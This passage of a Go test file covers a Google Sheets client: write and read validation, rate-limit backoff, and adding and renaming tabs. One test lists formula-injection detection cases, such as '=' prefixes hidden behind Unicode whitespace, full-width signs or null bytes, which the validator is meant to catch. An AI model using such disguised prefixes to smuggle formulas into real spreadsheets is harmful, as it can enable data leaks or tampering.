	f, m := newFakeSheets(t)
	ctx := context.Background()
	long := strings.Repeat("x", sheetCellMax+1)
	var many [][]any
	for range 101 {
		many = append(many, make([]any, 100))
	}
	writes := map[string]SheetWriteRequest{
		"no range":         {Rows: [][]any{{"a"}}},
		"control in range": {Range: "Pipe\nline!A1", Rows: [][]any{{"a"}}},
		"long range":       {Range: strings.Repeat("A", sheetRangeMax+1), Rows: [][]any{{"a"}}},
		"no rows":          {Range: "Pipeline"},
		"empty row":        {Range: "Pipeline", Rows: [][]any{{"a"}, {}}},
		"too many rows":    {Range: "Pipeline", Rows: make([][]any, sheetWriteRowsMax+1)},
		"too many cells":   {Range: "Pipeline", Rows: many},
		"nested list":      {Range: "Pipeline", Rows: [][]any{{"a", []any{"b"}}}},
		"object":           {Range: "Pipeline", Rows: [][]any{{map[string]any{"secret": "value"}}}},
		"long cell":        {Range: "Pipeline", Rows: [][]any{{long}}},
		"long once kept":   {Range: "Pipeline", Rows: [][]any{{"=" + long[2:]}}},
		"a dot range":      {Range: "..", Rows: [][]any{{"a"}}},
		"bad input":        {Range: "Pipeline", Rows: [][]any{{"a"}}, Input: "typed"},
		"raw formulas":     {Range: "Pipeline", Rows: [][]any{{"=1"}}, Input: SheetInputRaw, Formulas: true},
	}
	for name, req := range writes {
		for _, call := range []func(context.Context, string, string, SheetWriteRequest) (SheetWriteResult, error){m.AppendSheetRows, m.UpdateSheetRange} {
			_, err := call(ctx, "smore", testSheetID, req)
			if !errors.Is(err, ErrInvalidInput) {
				t.Errorf("%s: %v, want ErrInvalidInput", name, err)
			}
			if err != nil && (strings.Contains(err.Error(), "secret") || strings.Contains(err.Error(), "xxxx")) {
				t.Errorf("%s: the error quotes a value: %v", name, err)
			}
		}
	}
	reads := map[string]SheetReadRequest{"no range": {}, "bad render": {Range: "Pipeline", Render: "pretty"}}
	for name, req := range reads {
		if _, err := m.ReadSheetRange(ctx, "smore", testSheetID, req); !errors.Is(err, ErrInvalidInput) {
			t.Errorf("read %s: %v, want ErrInvalidInput", name, err)
		}
	}
	if _, err := m.ListSheetTabs(ctx, "smore", "not an id"); !errors.Is(err, ErrInvalidInput) {
		t.Errorf("a bad id: %v", err)
	}
	if calls := f.called(); len(calls) != 0 {
		t.Errorf("bad input reached Google: %v", calls)
	}
}

func TestSheetsBackOffOnRateLimit(t *testing.T) {
	f, m := newFakeSheets(t)
	fastWaits(t, time.Millisecond, time.Millisecond)
	f.limited = 2
	if _, err := m.AppendSheetRows(context.Background(), "smore", testSheetID, SheetWriteRequest{Range: "Pipeline", Rows: [][]any{{"a"}}}); err != nil {
		t.Fatalf("after two 429s: %v", err)
	}
	if n := len(f.called()); n != 3 {
		t.Errorf("calls = %d, want 3", n)
	}
	if c := f.cell("Pipeline", 0, 0); c.v != "a" {
		t.Errorf("A1 = %+v; the retried append wrote once? rows %v", c, f.tab("Pipeline").rows)
	}
	f.limited = 3
	_, err := m.ReadSheetRange(context.Background(), "smore", testSheetID, SheetReadRequest{Range: "Pipeline"})
	var gerr *googleapi.Error
	if !errors.As(err, &gerr) || gerr.Code != http.StatusTooManyRequests {
		t.Errorf("past the waits: %v, want Google's 429", err)
	}
}

func TestSheetsGoogleErrorsComeBack(t *testing.T) {
	f, m := newFakeSheets(t)
	f.missing = true
	_, err := m.ListSheetTabs(context.Background(), "smore", testSheetID)
	var gerr *googleapi.Error
	if !errors.As(err, &gerr) || gerr.Code != http.StatusNotFound {
		t.Errorf("a missing spreadsheet: %v, want Google's 404", err)
	}
}

func TestStartsFormula(t *testing.T) {
	for s, want := range map[string]bool{
		"=A1": true, "+A1": true, "-A1": true, "@A1": true, "  =A1": true, "\t+x": true, "=": true, "-": true, "+1 (555) 0100": true, "+1 555 0100": true,
		"\u00a0=A1": true, "\u3000=A1": true, "\u200b=A1": true, "\ufeff=A1": true, "\v=A1": true, "\f=A1": true, "\x00=A1": true,
		"＝IMAGE(1)": true, "＋A1": true, "－A1": true, "＠x": true, "-$": true, "-1+2": true, "+SUM(1)": true,
		"": false, "plain": false, "a=b": false, "-12": false, "+12.5": false, "-1,000.50": false, ".5": false, "-.5": false, "+3%": false, "1e9": false,
		"-1e-3": false, "'=A1": false, " 12": false, "-$500": false, "-$1,200.00": false, "-€50": false, "-500 €": false, "-1.234,56": false,
		"-12:30": false, "- 5": false, "-5 ": false, "$-5": false,
	} {
		if got := startsFormula(s); got != want {
			t.Errorf("startsFormula(%q) = %v, want %v", s, got, want)
		}
	}
}

// batches are the batchUpdate bodies the fake got, as JSON.
func (f *fakeSheets) batches() []string {
	f.mu.Lock()
	defer f.mu.Unlock()
	var out []string
	for _, b := range f.bodies {
		if _, ok := b["requests"]; ok {
			j, _ := json.Marshal(b)
			out = append(out, string(j))
		}
	}
	return out
}

func tabJSON(t *testing.T, tab SheetTab) string {
	t.Helper()
	b, err := json.Marshal(tab)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func TestAddSheetTab(t *testing.T) {
	f, m := newFakeSheets(t)
	ctx := context.Background()
	tab, err := m.AddSheetTab(ctx, "smore", testSheetID, SheetTabAdd{Title: "  General Workouts "})
	if err != nil {
		t.Fatal(err)
	}
	if got, want := tabJSON(t, tab), `{"id":1002,"title":"General Workouts","index":2,"type":"GRID","rows":1000,"columns":26}`; got != want {
		t.Errorf("added = %s\nwant %s", got, want)
	}
	calls := f.called()
	if len(calls) != 2 || !strings.HasPrefix(calls[0], "GET /v4/spreadsheets/"+testSheetID+"?") || !strings.HasPrefix(calls[1], "POST /v4/spreadsheets/"+testSheetID+":batchUpdate?") {
		t.Errorf("calls = %v, want one read of the tabs and one batchUpdate", calls)
	}
	if f := query(t, calls[0]).Get("fields"); !strings.Contains(f, "sheets.properties(sheetId,title") {
		t.Errorf("the tabs read asks for %q", f)
	}
	if got, want := f.batches(), []string{`{"requests":[{"addSheet":{"properties":{"title":"General Workouts"}}}]}`}; !slices.Equal(got, want) {
		t.Errorf("batchUpdate bodies = %v\nwant %v", got, want)
	}
	if f.tabs[2].title != "General Workouts" {
		t.Errorf("tabs = %v", f.tabs)
	}
}

// Index 0 is sent, an index past the last tab goes last, and the grid's size
// is Google's unless given. A spreadsheet's URL is its id.
func TestAddSheetTabIndexAndSize(t *testing.T) {
	f, m := newFakeSheets(t)
	ctx := context.Background()
	link := "https://docs.google.com/spreadsheets/u/1/d/" + testSheetID + "/edit#gid=0"
	first, err := m.AddSheetTab(ctx, "smore", link, SheetTabAdd{Title: "Summary", Index: new(int64(0)), Rows: 50, Columns: 8})
	if err != nil {
		t.Fatal(err)
	}
	if got, want := tabJSON(t, first), `{"id":1002,"title":"Summary","index":0,"type":"GRID","rows":50,"columns":8}`; got != want {
		t.Errorf("added = %s\nwant %s", got, want)
	}
	last, err := m.AddSheetTab(ctx, "smore", testSheetID, SheetTabAdd{Title: "Archive", Index: new(int64(99)), Columns: 4})
	if err != nil {
		t.Fatal(err)
	}
	if last.Index != 3 || last.Rows != 1000 || last.Columns != 4 {
		t.Errorf("past the end = %+v, want index 3, 1000 by 4", last)
	}
	want := []string{
		`{"requests":[{"addSheet":{"properties":{"gridProperties":{"columnCount":8,"rowCount":50},"index":0,"title":"Summary"}}}]}`,
		`{"requests":[{"addSheet":{"properties":{"gridProperties":{"columnCount":4},"index":3,"title":"Archive"}}}]}`,
	}
	if got := f.batches(); !slices.Equal(got, want) {
		t.Errorf("batchUpdate bodies = %v\nwant %v", got, want)
	}
	var order []string
	for _, tb := range f.tabs {
		order = append(order, tb.title)
	}
	if want := []string{"Summary", "Pipeline", "Q4 '26 notes", "Archive"}; !slices.Equal(order, want) {
		t.Errorf("tabs = %v, want %v", order, want)
	}
}

func TestRenameSheetTab(t *testing.T) {
	f, m := newFakeSheets(t)
	ctx := context.Background()
	// By title, ignoring case; gid 0 is sent.
	tab, err := m.RenameSheetTab(ctx, "smore", testSheetID, SheetTabRename{Tab: " pipeline", Title: "Leads"})
	if err != nil {
		t.Fatal(err)
	}
	if got, want := tabJSON(t, tab), `{"id":0,"title":"Leads","index":0,"type":"GRID","rows":1000,"columns":6}`; got != want {
		t.Errorf("renamed = %s\nwant %s", got, want)
	}
	// By gid, through the spreadsheet's URL.
	link := "https://docs.google.com/spreadsheets/d/" + testSheetID + "/edit#gid=1873"
	tab, err = m.RenameSheetTab(ctx, "smore", link, SheetTabRename{TabID: new(int64(1873)), Title: "Q4 notes"})
	if err != nil {
		t.Fatal(err)
	}
	if got, want := tabJSON(t, tab), `{"id":1873,"title":"Q4 notes","index":1,"type":"GRID","rows":1000,"columns":26,"hidden":true}`; got != want {
		t.Errorf("renamed = %s\nwant %s", got, want)
	}
	// A tab's own title in another case is no clash.
	if _, err := m.RenameSheetTab(ctx, "smore", testSheetID, SheetTabRename{Tab: "Leads", Title: "LEADS"}); err != nil {
		t.Errorf("a change of case: %v", err)
	}
	want := []string{
		`{"requests":[{"updateSheetProperties":{"fields":"title","properties":{"sheetId":0,"title":"Leads"}}}]}`,
		`{"requests":[{"updateSheetProperties":{"fields":"title","properties":{"sheetId":1873,"title":"Q4 notes"}}}]}`,
		`{"requests":[{"updateSheetProperties":{"fields":"title","properties":{"sheetId":0,"title":"LEADS"}}}]}`,
	}
	if got := f.batches(); !slices.Equal(got, want) {
		t.Errorf("batchUpdate bodies = %v\nwant %v", got, want)
	}
	if f.tabs[0].title != "LEADS" || f.tabs[1].title != "Q4 notes" {
		t.Errorf("tabs = %q, %q", f.tabs[0].title, f.tabs[1].title)
	}
	if n := len(f.called()); n != 6 {
		t.Errorf("calls = %d, want a read and a write for each rename", n)
	}
}

// A bad title, a used title or a tab that isn't there is refused before any
// write, naming the problem.
func TestSheetTabsRefuseBeforeWriting(t *testing.T) {
	f, m := newFakeSheets(t)
	ctx := context.Background()
	long := strings.Repeat("é", sheetTitleMax+1)
	adds := map[string]struct {
		req  SheetTabAdd
		says string
	}{
		"empty":          {SheetTabAdd{}, "title is empty"},
		"spaces":         {SheetTabAdd{Title: " \t "}, "title is empty"},
		"long":           {SheetTabAdd{Title: long}, "over 100 characters"},
		"newline":        {SheetTabAdd{Title: "a\nb"}, "control character"},
		"used":           {SheetTabAdd{Title: "Pipeline"}, `already used by the tab "Pipeline"`},
		"used, any case": {SheetTabAdd{Title: "q4 '26 NOTES"}, `already used by the tab "Q4 '26 notes" (id 1873)`},
		"negative index": {SheetTabAdd{Title: "x", Index: new(int64(-1))}, "index"},
		"negative rows":  {SheetTabAdd{Title: "x", Rows: -5}, "rows and columns"},
		"huge grid":      {SheetTabAdd{Title: "x", Rows: 1_000_000, Columns: 11}, "10000000 cells"},
	}
	for name, c := range adds {
		_, err := m.AddSheetTab(ctx, "smore", testSheetID, c.req)
		if !errors.Is(err, ErrInvalidInput) || !strings.Contains(err.Error(), c.says) {
			t.Errorf("add %s: %v, want ErrInvalidInput saying %q", name, err, c.says)
		}
	}
	if _, err := m.AddSheetTab(ctx, "smore", "https://docs.google.com/document/d/"+testSheetID, SheetTabAdd{Title: "x"}); !errors.Is(err, ErrInvalidInput) {
		t.Errorf("a document's URL: %v", err)
	}
	renames := map[string]struct {
		req  SheetTabRename
		says string
	}{
		"neither":     {SheetTabRename{Title: "x"}, "exactly one of tab"},
		"spaces tab":  {SheetTabRename{Tab: "  ", Title: "x"}, "exactly one of tab"},
		"both":        {SheetTabRename{Tab: "Pipeline", TabID: new(int64(0)), Title: "x"}, "exactly one of tab"},
		"empty title": {SheetTabRename{Tab: "Pipeline", Title: " "}, "title is empty"},
		"long title":  {SheetTabRename{Tab: "Pipeline", Title: long}, "over 100 characters"},
		"used title":  {SheetTabRename{Tab: "Pipeline", Title: "Q4 '26 Notes"}, `already used by the tab "Q4 '26 notes"`},
		"no such tab": {SheetTabRename{Tab: "Workouts", Title: "x"}, `tab matches no tab; the spreadsheet's tabs are "Pipeline" (id 0), "Q4 '26 notes" (id 1873)`},
		"no such gid": {SheetTabRename{TabID: new(int64(5)), Title: "x"}, `tab_id matches no tab; the spreadsheet's tabs are "Pipeline" (id 0)`},
	}
	for name, c := range renames {
		_, err := m.RenameSheetTab(ctx, "smore", testSheetID, c.req)
		if !errors.Is(err, ErrInvalidInput) || !strings.Contains(err.Error(), c.says) {
			t.Errorf("rename %s: %v, want ErrInvalidInput saying %q", name, err, c.says)
		}
	}
	for _, call := range f.called() {
		if !strings.HasPrefix(call, "GET ") {
			t.Errorf("a refused call wrote: %s", call)
		}
	}
	if b := f.batches(); len(b) != 0 {
		t.Errorf("batchUpdates = %v", b)
	}
}

// A tab another writer adds between the read and the write: Google's 400
// comes back, and the add isn't tried again.
func TestAddSheetTabRaceComesBack(t *testing.T) {
	f, m := newFakeSheets(t)
	f.onBatch = func() { f.tabs = append(f.tabs, &fakeTab{id: 77, title: "Workouts", cols: 26}) }
	_, err := m.AddSheetTab(context.Background(), "smore", testSheetID, SheetTabAdd{Title: "workouts"})
	var gerr *googleapi.Error
	if !errors.As(err, &gerr) || gerr.Code != http.StatusBadRequest {
		t.Errorf("a race: %v, want Google's 400", err)
	}
	if n := len(f.batches()); n != 1 {
		t.Errorf("batchUpdates = %d, want 1", n)
	}
}

func query(t *testing.T, call string) url.Values {
	t.Helper()
	_, raw, _ := strings.Cut(call, "?")
	q, err := url.ParseQuery(raw)
	if err != nil {
		t.Fatal(err)
	}
	return q
}
